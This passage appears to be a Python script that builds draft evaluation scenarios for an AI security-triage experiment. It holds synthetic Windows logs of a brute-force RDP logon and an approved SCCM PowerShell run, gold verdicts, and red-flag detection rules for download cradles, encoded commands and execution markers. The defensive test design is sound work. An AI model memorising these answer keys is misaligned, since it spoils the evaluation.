"""Builds the five E2 scenario DRAFTS, revision v2 (design revision 4), for independent review.

Status: DEVELOPMENT / POLICY-VALIDATION CASES. Under design option A (recommended in docs/experiment_design_qwen_roles.md,
rev 4) these drafts are NOT confirmatory held-out data: they were written together with the policies, and the deterministic
baseline D0 reproduces every expected verdict. v0 (build_drafts.py) and v1 (build_drafts_v1.py) and their JSON files are kept
unchanged; this builder verifies that they are unchanged before it does anything.

    python -I evaluation/scenarios/drafts_for_review/build_drafts_v2.py            # build; refuses to overwrite a different file
    python -I evaluation/scenarios/drafts_for_review/build_drafts_v2.py --check    # rebuild in memory, verify the file is identical
    python -I evaluation/scenarios/drafts_for_review/build_drafts_v2.py --selftest # negative tests of every validator (no writes
                                                                                   # to the repository; uses a temp dir)
    python -I evaluation/scenarios/drafts_for_review/build_drafts_v2.py --force    # overwrite v2 deliberately

Validation (the build fails on any violation):
  * every event validates against aegis.security.schemas.NormalizedEvent (unchanged schema), carries NO key outside the schema
    (pydantic would drop it silently) and survives a validate -> dump round trip unchanged (silent field loss is detected);
  * event uids are unique and prefixed by the scenario dataset; Windows records carry a per-channel EventRecordID and the
    record-identity keys (PROV-1.0 dedup keys) are unique within a scenario, so no draft contains accidental duplicates;
  * telemetry groups and context records partition the events; every reference (evidence for/against, telemetry gaps,
    indicators, red flags, applicability rows) resolves to an event of the SAME scenario;
  * labels belong to the 21-label taxonomy; expected labels are a subset of acceptable labels; gold enums are valid; every
    draft carries the required analysis sections;
  * the deterministic facts each justification relies on are recomputed from the events and asserted (process identity,
    entailment, context applicability per dimension, red flags with provenance roots, TI tier, P1/P1S/P2 facts, decoding);
  * output is deterministic; only the v2 path is ever written, and an existing different file needs --force.

The helpers below are DRAFT-VALIDATION fact checks mirroring the proposed PROV-1.0 / CTX-1.0 / AGG-2.0 definitions. They do
NOT compute verdicts and are NOT the frozen implementation (written and unit-tested only after approval). Gold verdicts are
hand-derived and recorded with their derivation path.
"""
from __future__ import annotations

import argparse
import base64
import copy
import hashlib
import ipaddress
import json
import sys
import tempfile
from datetime import datetime, timedelta
from pathlib import Path, PureWindowsPath

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT))

from aegis.security.process_analysis import command_features, decode_encoded_command  # noqa: E402
from aegis.security.schemas import NormalizedEvent  # noqa: E402

HERE = Path(__file__).resolve().parent
OUT = HERE / "qwen_roles_drafts_v2.json"
PRIOR = {"qwen_roles_drafts_v0.json": "234d9b8174b72a8c", "qwen_roles_drafts_v1.json": "f6d0e7d75b002935"}
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CCM = r"C:\Windows\CCM\CcmExec.exe"
FIELDS = set(NormalizedEvent.model_fields)

TAXONOMY = {
    "malicious_indicative": ["brute_force_authentication", "credential_dumping", "obfuscated_command",
                             "command_interpreter_execution", "ingress_tool_transfer", "scheduled_task_persistence",
                             "local_account_creation", "account_privilege_change", "remote_service_lateral_movement",
                             "registry_run_key_persistence", "service_creation", "log_clearing_or_defense_impairment",
                             "signed_binary_proxy_execution", "wmi_execution", "malicious_document_execution",
                             "known_malicious_indicator"],
    "benign_indicative": ["trusted_signed_software", "sanctioned_admin_activity", "normal_user_activity"],
    "non_committal": ["unknown_behaviour", "insufficient_information"],
}
LABELS = {l for v in TAXONOMY.values() for l in v}
VERDICTS = {"malicious", "benign", "insufficient_evidence", "conflicting"}
COMPROMISE = {"none_observed", "attempted", "probable", "confirmed", "undetermined"}
TRIAGE = {"critical", "high", "medium", "low"}
CONTEXT_KINDS = {"change_record", "threat_intel_match", "telemetry_gap", "endpoint_reference", "agent_execution_log"}
REQUIRED_SECTIONS = ("gold", "telemetry_groups", "context_records", "context_applicability", "expected_indicators",
                     "expected_red_flags", "aggregation_path", "compromise_path", "triage_path", "evidence_for",
                     "evidence_against", "telemetry_gaps", "what_would_change", "alternative_outcomes",
                     "label_sensitivity", "changes_from_v1", "events")

# RFC 5737 documentation ranges stand in for PUBLIC addresses. ipaddress.is_private is True for them, so "public" is defined
# explicitly (the legacy reviewer uses is_private - a disclosed D0L limitation; legacy code is not modified).
NON_PUBLIC = [ipaddress.ip_network(n) for n in ("10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "127.0.0.0/8",
                                                 "169.254.0.0/16", "::1/128", "fc00::/7", "fe80::/10")]
USER_WRITABLE = ("\\users\\public\\", "\\appdata\\", "\\temp\\", "\\programdata\\")
SCRIPT_OR_EXE = (".ps1", ".exe", ".dll", ".bat", ".cmd", ".vbs", ".js", ".hta", ".scr")
OFFICE = {"winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe", "onenote.exe", "mspub.exe"}
INTERPRETERS = {"powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe"}
EXECUTE_MARKERS = ("iex", "invoke-expression", "& '", '& "', "start-process", "-file ")


# ------------------------------------------------------------------------------------------------ basic helpers
def is_public(ip: str) -> bool:
    a = ipaddress.ip_address(ip)
    return not any(a in n for n in NON_PUBLIC)


def b64ps(s: str) -> str:
    return base64.b64encode(s.encode("utf-16-le")).decode()


def ts(s: str) -> datetime:
    return datetime.fromisoformat(s.replace("Z", "+00:00"))


def base(p) -> str:
    return PureWindowsPath(p or "").name.lower()


def sha(s: str) -> str:
    return hashlib.sha256(s.encode("utf-8")).hexdigest()


def check_event(e: dict) -> dict:
    """Schema validation + silent-field-loss detection (extra keys, round-trip alteration)."""
    extra = set(e) - FIELDS
    assert not extra, f"{e.get('event_uid')}: keys outside NormalizedEvent would be dropped silently: {sorted(extra)}"
    m = NormalizedEvent.model_validate(e)
    back = m.model_dump(mode="json", exclude_unset=True)
    if "timestamp" in e:
        assert m.timestamp is not None and m.timestamp.tzinfo is not None, f"{e['event_uid']}: timestamp lacks a timezone (malformed)"
        assert m.timestamp == ts(e["timestamp"]), f"{e['event_uid']}: timestamp altered"
        back["timestamp"] = e["timestamp"]
    assert back == e, f"{e['event_uid']}: schema round trip altered the event: {back} != {e}"
    return e


def ev(ds: str, n: int, t: str, **kw) -> dict:
    return check_event({"event_uid": f"{ds}:{n}", "dataset": ds, "record_ref": f"{ds}.jsonl#{n}", "timestamp": t, **kw})


def by_uid(evs):
    return {e["event_uid"]: e for e in evs}


# ------------------------------------------------------------------------------------------------ PROV-1.0 fact helpers
def dedup_key(e: dict):
    """Record identity: (host, channel/provider, EventRecordID) when present, else (provider, record_ref)."""
    rid = (e.get("metadata") or {}).get("EventRecordID")
    if rid is not None:
        return ("rec", e.get("hostname"), e.get("channel") or e.get("provider"), rid)
    return ("ref", e.get("provider"), e.get("record_ref"))


def process_identity(e: dict, evs: list) -> str | None:
    """Stable process identity. Sysmon ProcessGuid when present; else host+PID+start time+image of the latest preceding
    creation record of that PID (PID alone is never an identity); else an explicitly UNANCHORED identity."""
    if e.get("process_id") is None:
        return None
    g = (e.get("metadata") or {}).get("ProcessGuid")
    if g:
        return f"{e.get('hostname')}|guid:{g}"
    cands = [c for c in evs if c.get("category") == "process_creation" and c.get("hostname") == e.get("hostname")
             and c.get("process_id") == e.get("process_id") and ts(c["timestamp"]) <= ts(e["timestamp"])]
    if cands:
        c = max(cands, key=lambda x: (ts(x["timestamp"]), x["event_uid"]))
        return f"{c['hostname']}|pid:{c['process_id']}|start:{c['timestamp']}|{base(c.get('process_name'))}"
    return f"{e.get('hostname')}|pid:{e.get('process_id')}|UNANCHORED|{base(e.get('process_name'))}"


def creation_of(pi: str, evs: list):
    for c in evs:
        if c.get("category") == "process_creation" and process_identity(c, evs) == pi:
            return c
    return None


def decoded_or_plain(cmd: str) -> str:
    return decode_encoded_command(cmd) or cmd


def entailed(e: dict, evs: list) -> bool:
    """A network/file record is a direct consequence of its process's command when the destination host or the file path
    appears literally in the plain or decoded command of the same process instance."""
    c = creation_of(process_identity(e, evs), evs)
    if not c or not c.get("command_line"):
        return False
    text = (c["command_line"] + " " + (decode_encoded_command(c["command_line"]) or "")).lower()
    if e.get("dest_ip"):
        return e["dest_ip"].lower() in text
    tgt = str((e.get("metadata") or {}).get("TargetFilename", "")).lower()
    return bool(tgt) and tgt in text


def partial_decode_prefix(cmd: str) -> str | None:
    """Decode the longest valid base64 prefix (multiple of 4 chars, even UTF-16 length) of an -EncodedCommand payload."""
    tok = cmd.split("-EncodedCommand", 1)[1].strip().split()[0]
    n = (len(tok) // 4) * 4
    raw = base64.b64decode(tok[:n])
    return raw[: len(raw) // 2 * 2].decode("utf-16-le")


# ------------------------------------------------------------------------------------------------ CTX-1.0 fact helpers
def change_applicability(change: dict, proc: dict, agent_logs=()) -> tuple[str, dict]:
    """Per-dimension applicability of a change record to a PROCESS behaviour instance.
    Dimension values: match | mismatch | undeclared | not_observable. An undeclared required dimension is never a wildcard."""
    m = change["metadata"]
    d = {"status": "match" if m.get("status") == "approved" else "mismatch",
         "host": "match" if proc.get("hostname") in (m.get("scope_hosts") or []) else "mismatch",
         "time": "match" if ts(m["window_start"]) <= ts(proc["timestamp"]) <= ts(m["window_end"]) else "mismatch"}
    imgs = m.get("mechanism_images")
    d["mechanism"] = "undeclared" if imgs is None else (
        "match" if base(proc.get("parent_process")) in imgs or base(proc.get("process_name")) in imgs else "mismatch")
    prn = m.get("scope_principals")
    d["principal"] = "undeclared" if prn is None else ("match" if proc.get("username") in prn else "mismatch")
    acts = m.get("approved_actions")
    action = None
    if acts is None:
        d["action"] = "undeclared"
    else:
        h = sha(decoded_or_plain(proc.get("command_line") or ""))
        action = next((a for a in acts if a.get("script_sha256") == h), None)
        d["action"] = "match" if action else "mismatch"
    if action and action.get("deployment_id"):
        logs = [g for g in agent_logs if g.get("hostname") == proc.get("hostname")
                and timedelta(0) <= ts(proc["timestamp"]) - ts(g["timestamp"]) <= timedelta(seconds=60)]
        if not logs:
            d["deployment_id"] = "not_observable"
        else:
            ok = any(g["metadata"].get("ScriptGuid") == action["deployment_id"]
                     and g["metadata"].get("ScriptHash") == action["script_sha256"] for g in logs)
            d["deployment_id"] = "match" if ok else "mismatch"
    if d["status"] == "mismatch":
        return "NOT_APPROVED", d
    if "mismatch" in (d["host"], d["time"], d["mechanism"]):
        return "UNRELATED", d
    if "mismatch" in d.values():
        return "CONTRADICTED", d
    if "undeclared" in d.values():
        return "PARTIAL", d
    return "FULL", d


def endpoint_list_applicability(ref: dict, net: dict, proc: dict) -> tuple[str, dict]:
    """A vendor endpoint list covers a network behaviour instance only for the observed publisher, process and version."""
    m, pm = ref["metadata"], proc.get("metadata") or {}
    ver = ".".join(str(pm.get("FileVersion", "")).split(".")[:2])
    d = {"publisher": "match" if m.get("publisher") == pm.get("Publisher") and pm.get("SignatureStatus") == "Valid" else "mismatch",
         "process": "match" if m.get("process") == base(net.get("process_name")) else "mismatch",
         "version": "match" if ver in (m.get("covers_versions") or []) else "mismatch"}
    if "mismatch" in d.values():
        return "NOT_COVERING", d
    d["destination"] = "match" if net.get("dest_ip") in m.get("endpoints", []) else "mismatch"
    return ("FULL" if d["destination"] == "match" else "CONTRADICTED"), d


def ti_tier(ti: dict, observed: dict) -> tuple[str, float]:
    """TI quality tier (high|medium|low). Age in days as a real number (no flooring); last_seen at/after the event = age 0.
    Missing or malformed fields -> low (a defective TI record never adds weight)."""
    m = ti.get("metadata") or {}
    try:
        exact = m["match_type"] == "exact" and m["indicator"] == observed["dest_ip"]
        relevant = m["matched_on"] == "observed_connection" and m["matched_event"] == observed["event_uid"]
        age = max(0.0, (ts(observed["timestamp"]) - ts(m["last_seen"] + "T00:00:00Z")).total_seconds() / 86400)
        conf, rel, shared = m["confidence"], m["source_reliability"], m["shared_infrastructure"]
    except (KeyError, TypeError, ValueError):
        return "low", float("nan")
    if exact and relevant and age <= 30 and conf == "high" and rel in {"vetted_commercial", "isac", "internal"} and shared is False:
        return "high", round(age, 2)
    if exact and relevant and age <= 90 and conf in {"medium", "high"} and shared is not True:
        return "medium", round(age, 2)
    return "low", round(age, 2)


def red_flags(evs: list, applicable_lists=()) -> dict:
    """RF1-RF7 per event uid, each with its provenance root. Contextual features (ExecutionPolicy Bypass, -NoProfile,
    -NonInteractive) are never red flags. RF6 uses only APPLICABLE allow-lists (a stale list yields no RF6)."""
    out = {}
    for e in evs:
        rf = []
        pi = process_identity(e, evs)
        proot = f"PI:{pi}" if pi else None
        f = command_features(e.get("command_line")) if e.get("command_line") else None
        if f and f.download_cradle:
            rf.append(("RF1_download_cradle", proot))
        if f and f.hidden_window:
            rf.append(("RF2_hidden_window", proot))
        if e.get("category") == "process_creation" and base(e.get("parent_process")) in OFFICE and base(e.get("process_name")) in INTERPRETERS:
            rf.append(("RF3_office_parent_of_interpreter", proot))
        if e.get("category") == "network_connection" and e.get("dest_ip") and is_public(e["dest_ip"]) and pi:
            c = creation_of(pi, evs)
            cf = command_features(c["command_line"]) if c and c.get("command_line") else None
            if cf and (cf.encoded_command or cf.download_cradle):
                rf.append(("RF4_public_destination_of_encoded_or_cradle_process", proot))  # consequence: same root
        tgt = str((e.get("metadata") or {}).get("TargetFilename", "")).lower()
        if e.get("category") == "file_creation" and tgt.endswith(SCRIPT_OR_EXE) and any(u in tgt for u in USER_WRITABLE):
            rf.append(("RF5_script_or_executable_in_user_writable_path", proot if entailed(e, evs) else f"BI:{e['event_uid']}"))
        if e.get("category") == "network_connection" and e.get("dest_ip"):
            for ref, verdict in applicable_lists:
                if verdict == "CONTRADICTED" and ref["metadata"]["process"] == base(e.get("process_name")):
                    rf.append(("RF6_destination_outside_applicable_allow_list", f"OBS:{e['dest_ip']}"))
        if rf:
            out[e["event_uid"]] = rf
    return out


def rf_view(rfs: dict) -> dict:
    return {u: [r for r, _ in v] for u, v in rfs.items()}


def rf_roots(rfs: dict) -> list:
    return sorted({root for v in rfs.values() for _, root in v})


def p1_facts(evs: list, threshold: int = 10, window=timedelta(minutes=10), success_within=timedelta(minutes=30)) -> dict:
    """P1 keys: (target host, source IP, target account). Records are de-duplicated by record identity first."""
    seen, fails, succ = set(), {}, []
    for e in sorted(evs, key=lambda x: (ts(x["timestamp"]), x["event_uid"])):
        k = dedup_key(e)
        if k in seen:
            continue
        seen.add(k)
        if e.get("category") == "auth_failure" and (e.get("metadata") or {}).get("SubStatus") in {"0xC000006A", "0xC0000064"}:
            fails.setdefault((e["hostname"], e["source_ip"], e["username"]), []).append(e)
        elif e.get("category") == "auth_success":
            succ.append(e)
    best_key, best = None, []
    for key, fl in fails.items():
        i = 0
        for j in range(len(fl)):
            while ts(fl[j]["timestamp"]) - ts(fl[i]["timestamp"]) > window:
                i += 1
            if j - i + 1 > len(best):
                best_key, best = key, fl[i:j + 1]
    res = {"p1": len(best) >= threshold, "failures_in_window": len(best), "key": best_key,
           "window_span_s": (ts(best[-1]["timestamp"]) - ts(best[0]["timestamp"])).total_seconds() if best else None}
    if res["p1"]:
        last = ts(best[-1]["timestamp"])
        s = [x for x in succ if (x["hostname"], x["source_ip"], x["username"]) == best_key
             and timedelta(0) < ts(x["timestamp"]) - last <= success_within]
        res["p1s"] = bool(s)
        res["success_uid"] = s[0]["event_uid"] if s else None
        res["success_after_last_failure_s"] = (ts(s[0]["timestamp"]) - last).total_seconds() if s else None
        res["logon_types_failures"] = sorted({x["metadata"]["LogonType"] for x in best})
        res["logon_type_success"] = s[0]["metadata"]["LogonType"] if s else None
    return res


def concealment(f) -> list:
    """Concealment = encoded command, hidden window, or a second-level encoding inside decoded text. Never -NoProfile,
    -NonInteractive or -ExecutionPolicy Bypass. All features of one command form ONE concealment observation."""
    c = []
    if f.encoded_command:
        c.append("encoded_command")
    if f.hidden_window:
        c.append("hidden_window")
    if f.decoded_text and "frombase64string" in f.decoded_text.lower():
        c.append("nested_base64")
    return c


def p2_facts(proc: dict, evs: list, link=timedelta(seconds=60)) -> dict:
    f = command_features(proc["command_line"])
    pi = process_identity(proc, evs)
    text = (f.decoded_text or proc["command_line"]).lower()
    nets = [e for e in evs if e.get("category") == "network_connection" and process_identity(e, evs) == pi
            and e.get("dest_ip") in f.ips and timedelta(0) <= ts(e["timestamp"]) - ts(proc["timestamp"]) <= link]
    files = [e for e in evs if e.get("category") == "file_creation" and process_identity(e, evs) == pi and entailed(e, evs)]
    http = [e for e in evs if e.get("category") == "proxy_http" and nets and e.get("dest_ip") == nets[0]["dest_ip"]
            and e.get("source_ip") == nets[0].get("source_ip") and abs(ts(e["timestamp"]) - ts(nets[0]["timestamp"])) <= timedelta(seconds=5)]
    ok_http = [e for e in http if 200 <= int(e["metadata"]["status"]) < 300 and int(e["metadata"]["bytes_received"]) > 0]
    return {"download_indicator": f.download_cradle, "execute_indicator": any(m in text for m in EXECUTE_MARKERS),
            "connection_to_cradle_host_uids": [e["event_uid"] for e in nets], "concealment": concealment(f),
            "transfer_evidence_uids": [e["event_uid"] for e in ok_http] + [e["event_uid"] for e in files],
            "transfer_status": "transferred" if ok_http or files else ("attempted" if nets else "not_observed"),
            "process_identity": pi}


# ================================================================================================ scenarios
S = []

# 1 ---------------------------------------------------------------------------------------- brute force + success
ds = "v2draft01_bruteforce_success"
WS = "DESKTOP-8F3K2LQ"   # neutral default-style client name (v1 used 'KALI-01', a lexical cue)
evs = [ev(ds, i + 1, f"2026-03-14T02:{10 + (i * 10) // 60:02d}:{(i * 10) % 60:02d}Z", event_id=4625, hostname="srv07",
          username="backupadmin", source_ip="203.0.113.88", provider="Microsoft-Windows-Security-Auditing", channel="Security",
          category="auth_failure",
          metadata={"EventRecordID": 880101 + i, "LogonType": 3, "Status": "0xC000006D", "SubStatus": "0xC000006A",
                    "WorkstationName": WS, "AuthenticationPackageName": "NTLM"}) for i in range(12)]
evs.append(ev(ds, 13, "2026-03-14T02:13:40Z", event_id=4624, hostname="srv07", username="backupadmin", source_ip="203.0.113.88",
              provider="Microsoft-Windows-Security-Auditing", channel="Security", category="auth_success",
              metadata={"EventRecordID": 880113, "LogonType": 10, "TargetLogonId": "0x3E7A12", "WorkstationName": WS}))
evs.append(ev(ds, 14, "2026-03-14T02:13:41Z", event_id=4672, hostname="srv07", username="backupadmin",
              provider="Microsoft-Windows-Security-Auditing", channel="Security", category="privilege_assigned",
              metadata={"EventRecordID": 880114, "SubjectLogonId": "0x3E7A12", "PrivilegeList": "SeDebugPrivilege SeBackupPrivilege"}))
U = by_uid(evs)
fails = [e for e in evs if e["category"] == "auth_failure"]
p1 = p1_facts(evs)
assert p1["p1"] and p1["failures_in_window"] == 12 and p1["window_span_s"] == 110
assert p1["key"] == ("srv07", "203.0.113.88", "backupadmin") and is_public("203.0.113.88")
assert p1["p1s"] and p1["success_uid"] == f"{ds}:13" and p1["success_after_last_failure_s"] == 110      # corrected (v1 said 230 s)
assert p1["logon_types_failures"] == [3] and p1["logon_type_success"] == 10                            # NLA: types differ by design
assert U[f"{ds}:14"]["metadata"]["SubjectLogonId"] == U[f"{ds}:13"]["metadata"]["TargetLogonId"]
rf1 = red_flags(evs)
assert not rf1
S.append({
    "draft_id": ds, "title": "External password guessing against an RDP-exposed server, then a successful logon of the same account",
    "gold": {"verdict": "malicious", "compromise_assessment": "probable", "triage_priority": "critical"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [e["event_uid"] for e in fails], "behaviour_instance": "12 distinct authentication attempts (one key)",
         "summary": "12x 4625 (LogonType 3, SubStatus 0xC000006A: wrong password, account exists) for backupadmin from 203.0.113.88, 110 s",
         "expected_labels": ["brute_force_authentication"], "acceptable_labels": ["brute_force_authentication"]},
        {"group": "G2", "event_uids": [f"{ds}:13"], "behaviour_instance": "1 successful logon",
         "summary": "4624 LogonType 10 logon success, same account and source",
         "expected_labels": ["insufficient_information"],
         "acceptable_labels": ["insufficient_information", "normal_user_activity", "unknown_behaviour", "brute_force_authentication"],
         "acceptable_labels_c3_c4": ["insufficient_information", "unknown_behaviour", "brute_force_authentication"],
         "incorrect_labels_note": ("C1/C2 see the success alone, so normal_user_activity is acceptable there; the C3/C4 structured "
                                   "summary states the preceding failures, so normal_user_activity is NOT acceptable in C3/C4. "
                                   "brute_force_authentication on G2 is acceptable but unsupported (G2 holds no failures) and "
                                   "carries no weight; the success is used only through the deterministic P1S correlation.")},
        {"group": "G3", "event_uids": [f"{ds}:14"], "behaviour_instance": "privileges of the new logon session",
         "summary": "4672 special privileges assigned to that logon session (same logon id)",
         "expected_labels": ["insufficient_information"],
         "acceptable_labels": ["insufficient_information", "unknown_behaviour", "normal_user_activity"],
         "incorrect_labels_note": "account_privilege_change is wrong: 4672 records the privileges of an admin logon, not a change"}],
    "context_records": [],
    "context_applicability": [],
    "provenance": {"dedup": "12 failure records have distinct EventRecordIDs 880101-880112; no duplicates",
                   "auth_correlation_keys": "target host srv07 + source IP 203.0.113.88 + target account backupadmin",
                   "logon_type_note": ("failures LogonType 3 (Network Level Authentication pre-authenticates RDP over the network "
                                       "logon path), success LogonType 10 (RemoteInteractive). LogonType is recorded but is NOT a "
                                       "correlation key, because NLA makes it differ between failure and success. This is a "
                                       "modelling assumption about NLA-enabled RDP, stated for review.")},
    "expected_indicators": [
        {"id": "P1", "tier": "correlated_pattern", "refs": [e["event_uid"] for e in fails], "anchor": "G1 labelled brute_force_authentication",
         "facts": "12 de-duplicated failures, one key, span 110 s (threshold >= 10 within 10 min)"},
        {"id": "P1S", "tier": "correlated_pattern", "refs": [f"{ds}:13"],
         "facts": "4624 same host + source + account, 110 s after the last failure (threshold <= 30 min)"}],
    "expected_red_flags": rf_view(rf1),
    "aggregation_path": ("AGG-2.0: S none; P1S established (anchor label on G1 + deterministic correlation); no context record, "
                         "so no M constituent sits on a FULL-covered root -> V1 malicious."),
    "compromise_path": "P1S without an observed post-logon action -> probable (COMP rule C-P1S). Not confirmed.",
    "triage_path": "TRIAGE-2.0 T1 critical: unexplained P other than attempted-only P1 (P1S); compromise >= probable.",
    "evidence_for": [
        {"claim": "sustained password guessing against one existing account from one public source", "refs": [e["event_uid"] for e in fails],
         "check": "12 failures, span 110 s, SubStatus 0xC000006A, source public (RFC 5737 stand-in)"},
        {"claim": "the guessing source then authenticated successfully as that account", "refs": [f"{ds}:13"],
         "check": "same host + source + account; 110 s after the last failure (02:11:50 -> 02:13:40)"},
        {"claim": "the resulting session is privileged", "refs": [f"{ds}:14"], "check": "SubjectLogonId == TargetLogonId 0x3E7A12"}],
    "evidence_against": [
        {"claim": "no post-logon activity is observed, so the compromise is PROBABLE, not CONFIRMED", "refs": [f"{ds}:13", f"{ds}:14"]},
        {"claim": ("the legitimate owner may have logged on from the same address (e.g. shared NAT) after a misconfigured "
                   "client failed 12 times; nothing in the data excludes it"), "refs": [f"{ds}:13"]}],
    "telemetry_gaps": [
        "no process-creation telemetry for srv07 after 02:13:40 (cannot link actions to logon id 0x3E7A12)",
        "no TerminalServices session events (21/24/25) with client address",
        "no firewall/VPN/NAT records identifying who uses 203.0.113.88",
        "no out-of-band confirmation from the account owner"],
    "what_would_change": [
        "post-logon actions linked to logon id 0x3E7A12 that are themselves indicators (or owner denial recorded as context) -> compromise confirmed",
        "owner confirms the logon and the source is the owner's known address -> the success is explained; P1 attempted remains; verdict per decision D-2",
        "fewer than 10 de-duplicated failures in 10 min -> P1 not met -> brute_force U only -> insufficient_evidence",
        "an approved penetration-test record that FULLY covers srv07, this source, account and window -> P1S explained -> not malicious"],
    "alternative_outcomes": {
        "malicious": "selected: P1S established, no applicable context",
        "conflicting": "not reachable: there is no context record at all",
        "insufficient_evidence": "only if the model gives G1 no supported brute_force_authentication label (no anchor)",
        "benign": "not reachable: no applicable legitimate context"},
    "label_sensitivity": {"c4_vs_c1": "SENSITIVE", "reachable_verdicts": ["malicious", "insufficient_evidence"],
                          "d0_labels": {"G1": ["brute_force_authentication"], "G2": ["unknown_behaviour"], "G3": ["unknown_behaviour"]},
                          "d0_verdict": "malicious", "d0_equals_gold": True, "c4_can_beat_d0": False},
    "changes_from_v1": [
        "time from last failure to success corrected to 110 s (v1 text said 230 s and 3 min 50 s; the events were already 110 s)",
        "WorkstationName 'KALI-01' replaced by a neutral default-style name (removes a lexical cue)",
        "failures re-modelled as LogonType 3 (NLA); success stays LogonType 10; LogonType documented as not a key",
        "EventRecordIDs added so de-duplication is checkable; correlation keys stated (host + source + account)",
        "G2 acceptable labels made condition-dependent (C3/C4 summaries reveal the failures)"],
    "open_questions": ["Is the NLA LogonType modelling acceptable?", "Is 'probable' right for a guessed-then-successful logon without follow-on activity?"],
    "events": evs})

# 2 ---------------------------------------------------------------------------------------- approved SCCM (benign)
ds = "v2draft02_sccm_approved"
script2 = "Get-CimInstance Win32_Product | Select-Object Name,Version"
cmd2 = "powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand " + b64ps(script2)
DEP2 = "5C1F2A9E-7B3D-4E21-9A0C-3D8E61F4B702"
evs = [
    ev(ds, 1, "2026-03-15T16:20:00Z", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2291", "status": "approved", "window_start": "2026-03-16T08:00:00Z",
                 "window_end": "2026-03-16T12:00:00Z", "scope_hosts": ["adm05"], "scope_principals": ["NT AUTHORITY\\SYSTEM"],
                 "mechanism": "SCCM Run Scripts", "mechanism_images": ["ccmexec.exe"],
                 "approved_actions": [{"action_type": "script_execution", "script_name": "Inventory-InstalledProducts",
                                       "script_sha256": sha(script2), "deployment_id": DEP2, "run_as": "NT AUTHORITY\\SYSTEM",
                                       "approved_destinations": [], "approved_paths": []}],
                 "description": "SCCM software inventory run"}),
    ev(ds, 2, "2026-03-16T09:14:02Z", hostname="adm05", provider="SCCM-Client/Scripts.log", category="agent_execution_log",
       metadata={"ScriptGuid": DEP2, "ScriptHash": sha(script2), "RunAs": "NT AUTHORITY\\SYSTEM", "State": "started"}),
    ev(ds, 3, "2026-03-16T09:14:03Z", event_id=1, hostname="adm05", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=7120,
       parent_process=CCM, parent_process_id=2304, command_line=cmd2, provider="Microsoft-Windows-Sysmon",
       channel="Microsoft-Windows-Sysmon/Operational", category="process_creation",
       metadata={"EventRecordID": 551201, "ProcessGuid": "{8d2f0b1a-1c43-65f5-a1b2-000000001c00}",
                 "ParentProcessGuid": "{8d2f0b1a-0f10-65f5-0e00-000000001c00}", "IntegrityLevel": "System"}),
    ev(ds, 4, "2026-03-16T09:14:05Z", event_id=3, hostname="adm05", username="NT AUTHORITY\\SYSTEM", process_name=CCM, process_id=2304,
       source_ip="10.20.4.15", dest_ip="10.20.0.5", dest_port=443, provider="Microsoft-Windows-Sysmon",
       channel="Microsoft-Windows-Sysmon/Operational", category="network_connection",
       metadata={"EventRecordID": 551202, "ProcessGuid": "{8d2f0b1a-0f10-65f5-0e00-000000001c00}", "dest_hostname": "sccm01.corp.example"}),
]
U = by_uid(evs)
f2 = command_features(cmd2)
assert f2.encoded_command and f2.exec_policy_bypass and f2.no_profile and not f2.download_cradle and not f2.hidden_window
assert decode_encoded_command(cmd2) == script2 and concealment(f2) == ["encoded_command"]
rf2 = red_flags(evs)
assert not rf2, "ExecutionPolicy Bypass / NoProfile must not produce a red flag"
cov2, dims2 = change_applicability(U[f"{ds}:1"], U[f"{ds}:3"], agent_logs=[U[f"{ds}:2"]])
assert cov2 == "FULL" and dims2["principal"] == "match" and dims2["action"] == "match" and dims2["deployment_id"] == "match", dims2
assert not any(is_public(e["dest_ip"]) for e in evs if e.get("dest_ip"))
assert process_identity(U[f"{ds}:4"], evs).endswith("{8d2f0b1a-0f10-65f5-0e00-000000001c00}")   # CcmExec, not PID 7120
S.append({
    "draft_id": ds, "title": "Approved SCCM inventory script (encoded PowerShell with ExecutionPolicy Bypass under CcmExec)",
    "gold": {"verdict": "benign", "compromise_assessment": "none_observed", "triage_priority": "low"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:3"], "behaviour_instance": "process start of PowerShell (ProcessGuid ...1c00, PID 7120)",
         "summary": "CcmExec -> powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand (decodes to Get-CimInstance Win32_Product)",
         "expected_labels": ["obfuscated_command"],
         "acceptable_labels": ["obfuscated_command", "command_interpreter_execution", "sanctioned_admin_activity"],
         "incorrect_labels_note": "ingress_tool_transfer / credential_dumping are wrong and unsupported (no download, no credential access)"},
        {"group": "G2", "event_uids": [f"{ds}:4"], "behaviour_instance": "CcmExec (its own process instance) network flow to the internal site server",
         "summary": "CcmExec -> internal SCCM server 10.20.0.5:443",
         "expected_labels": ["sanctioned_admin_activity"],
         "acceptable_labels": ["sanctioned_admin_activity", "trusted_signed_software", "normal_user_activity", "unknown_behaviour"],
         "incorrect_labels_note": "ingress_tool_transfer is unsupported under rev 4: a bare connection never supports it"}],
    "context_records": [
        {"record": "X1", "event_uids": [f"{ds}:1"], "kind": "change_record",
         "facts": "approved CHG-2291; adm05; 08:00-12:00; principal SYSTEM; mechanism image ccmexec.exe; approved script hash + deployment id"},
        {"record": "X2", "event_uids": [f"{ds}:2"], "kind": "agent_execution_log",
         "facts": "SCCM client Scripts.log: ScriptGuid and ScriptHash of the approved script started on adm05 1 s before PID 7120"}],
    "context_applicability": [{"record": "X1", "applies_to": f"{ds}:3", "result": cov2, "dimensions": dims2,
                               "note": "every required dimension is declared and matches; nothing is a wildcard"}],
    "provenance": {"process_identities": {f"{ds}:3": process_identity(U[f"{ds}:3"], evs), f"{ds}:4": process_identity(U[f"{ds}:4"], evs)},
                   "note": ("the network record belongs to CcmExec's own process instance, not to the PowerShell child; it carries "
                            "no indicator, so it needs no coverage")},
    "expected_indicators": [{"id": "U-obfuscated_command", "tier": "suspicious", "refs": [f"{ds}:3"],
                             "explained_by": "X1 FULL coverage of the root PI (+X2 deployment id); no red flag on the root"}],
    "expected_red_flags": rf_view(rf2),
    "contextual_features_not_red_flags": {f"{ds}:3": ["exec_policy_bypass", "no_profile"]},
